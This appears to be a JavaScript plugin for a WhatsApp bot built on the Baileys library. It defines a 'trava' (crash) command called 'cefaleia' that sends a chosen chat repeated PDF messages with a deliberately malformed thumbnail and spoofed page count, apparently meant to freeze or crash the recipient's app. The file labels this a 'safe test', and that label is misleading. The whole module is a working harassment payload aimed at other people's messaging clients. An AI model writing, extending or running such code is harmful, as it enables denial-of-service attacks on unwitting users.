import { PREFIX } from "../../../config.js";
import { executarTrava, novoId, numero, thumbPodre, THUMB, sleep } from "../../../utils/travaLib.js";

const mod = {
  slug: "cefaleia",
  nome: "cefaleia",
  async run(sock, jid, opts = {}) {
    const { prepareWAMessageMedia } = await import("baileys");
    const lado = Math.min(numero(opts, "lado", 128), 512);
    const paginas = Math.min(numero(opts, "paginas", 1), 10);
    const rep = Math.min(numero(opts, "rep", 1), 3);

    const up = await prepareWAMessageMedia(
      { document: THUMB, mimetype: "application/pdf", fileName: "cefaleia.pdf" },
      { upload: sock.waUploadToServer }
    );

    for (let i = 0; i < rep; i++) {
      await sock.relayMessage(
        jid,
        {
          documentMessage: {
            ...up.documentMessage,
            mimetype: "application/pdf",
            fileName: `cefaleia-${i}.pdf`,
            pageCount: paginas,
            fileLength: up.documentMessage?.fileLength ?? 0,
            jpegThumbnail: thumbPodre(lado),
            caption: "🦠 cefaleia " + i,
          },
        },
        { messageId: novoId() }
      );
      if (i < rep - 1) await sleep(300);
    }
  },
};

export default {
  name: "cefaleia",
  description: "Teste seguro de PDFs com metadados compactos.",
  commands: ["cefaleia", "trava-cefaleia"],
  usage: `${PREFIX}trava cefaleia --rep 5`,
  handle: (ctx) => executarTrava(ctx, mod),
};